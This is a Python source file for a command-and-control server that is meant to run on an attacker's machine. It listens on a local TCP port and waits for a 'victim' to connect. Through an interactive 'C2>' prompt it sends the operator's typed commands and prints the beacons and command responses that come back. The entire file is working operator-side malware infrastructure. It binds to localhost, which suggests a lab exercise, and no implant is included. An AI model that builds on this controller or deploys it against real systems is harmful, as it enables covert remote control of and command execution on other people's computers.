import socket

HOST = "127.0.0.1"
PORT = 5000


def send_message(connection, message):
    connection.sendall((message + "\n").encode())


def receive_message(connection):
    data = b""

    while b"\n" not in data:
        chunk = connection.recv(4096)

        if not chunk:
            return None

        data += chunk

    line, _ = data.split(b"\n", 1)

    return line.decode()


# -----------------------------
# Start C2 server
# -----------------------------

server = socket.socket(
    socket.AF_INET,
    socket.SOCK_STREAM
)

server.bind((HOST, PORT))
server.listen(1)

print(f"[+] C2 listening on {HOST}:{PORT}")
print("[*] Waiting for victim connection...")

connection, address = server.accept()

print(f"[+] Victim connected from {address}")

# -----------------------------
# Communication loop
# -----------------------------

while True:

    command = input("C2> ")

    send_message(
        connection,
        f"COMMAND|{command}"
    )

    if command == "EXIT":
        break

    # Wait for messages until we get
    # the response belonging to our command.

    while True:

        message = receive_message(connection)

        if message is None:
            print("[-] Victim disconnected.")
            break

        # -----------------------------
        # Beacon
        # -----------------------------

        if message.startswith("BEACON|"):

            print("[+] Beacon received")

            # Don't break here.
            # Keep waiting for the command response.
            continue

        # -----------------------------
        # Command response
        # -----------------------------

        if message.startswith("RESPONSE|"):

            parts = message.split("|", 2)

            if len(parts) == 3:

                command_name = parts[1]
                response = parts[2]

                print(
                    f"[Victim response to {command_name}]"
                )

                print(response)

            break

        # -----------------------------
        # Unknown message
        # -----------------------------

        print(f"[?] Unknown message: {message}")

connection.close()
server.close()

print("[*] Controller stopped.")